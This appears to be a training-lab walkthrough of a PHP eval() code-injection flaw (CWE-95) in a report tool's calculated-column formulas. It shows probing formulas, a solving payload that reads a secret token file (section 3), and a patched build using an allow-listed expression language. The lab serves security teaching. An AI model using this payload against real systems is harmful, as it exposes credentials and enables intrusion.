# CI-03 · Calculated report columns: PHP eval

**Account:** `leo.martins` (analyst) · **Feature:** Reports → Generate → Calculated columns ·
**Request:** `POST /reports/generate` (`columns[n][label]`, `columns[n][formula]`) ·
**Environment:** PHP 8.3.37 `eval()` (secure build: Symfony ExpressionLanguage 7.4.25)

Every formula and result below was run against the vulnerable and the secure build of the `calc-reports`
service, on the seeded overdue invoice `INV-2026-0101` (amount 4120.00, paid 1000.00, 42 days overdue).
The node token shown is from a test run; yours differs after every reset.

## 1. The feature

On **Reports → Generate**, pick a dataset (for example *Receivables*) and add a calculated column. The help
text documents placeholders for row fields: `{amount}`, `{paid}`, `{balance}`, `{days_overdue}`, `{tax}`,
`{customer}`, `{status}`, … Typical formulas:

| Formula | Value for INV-2026-0101 |
|---|---|
| `{amount} * 1.18` | `4861.599999999999` (NexaFlow rounds it for display) |
| `{days_overdue} > 30 ? 'Escalate' : 'Monitor'` | `Escalate` |

## 2. What evaluates the formula?

| Formula | Result |
|---|---|
| `{amount} *` | `Column 'Check': syntax error, unexpected token ";"` |
| `{customer}` | `Harbourline Foods Ltd` |
| `phpversion()` | `8.3.37` |
| `{amount} + 0 . ' ' . PHP_OS` | `4120 Linux` |

The error is PHP's own parser message, and it mentions a `;` you never typed: the service builds
`return <formula>;` and runs it with `eval()`. A PHP function call is therefore a valid "formula". This is
code injection through dynamic evaluation (CWE-95), not template injection: there is no template engine, and
no operating-system command is needed.

## 3. Complete the lab

Add a calculated column with this formula and generate the report:

```php
file_get_contents('/srv/worker/secrets/node-token')
```

Every row of the column shows the node token (`e4171eb78bb81a127e66d6481d000d16` in our run). The validator
sees it in the returned values and marks the lab solved.

## 4. The secure build

Switch to **Run against the patched build** and generate the same report:

| Formula | Result |
|---|---|
| `{amount} * 1.18` | `4861.599999999999` (unchanged) |
| `{days_overdue} > 30 ? 'Escalate' : 'Monitor'` | `Escalate` (unchanged) |
| `phpversion()` | `Column 'Check': the formula is not valid.` |
| `file_get_contents('/srv/worker/secrets/node-token')` | `Column 'Check': the formula is not valid.` |

The secure service parses formulas with Symfony ExpressionLanguage. `parse()` accepts only the row fields as
variable names and only `round`, `min`, `max` and `abs` as functions, and the values passed in are scalars.
No formula is ever turned into PHP code.

## Root cause and fix

Placeholder substitution plus `eval()` makes every formula PHP source code. No amount of filtering makes
`eval()` safe; use an expression language with an allow-list of variables and functions, and pass it only
plain values.
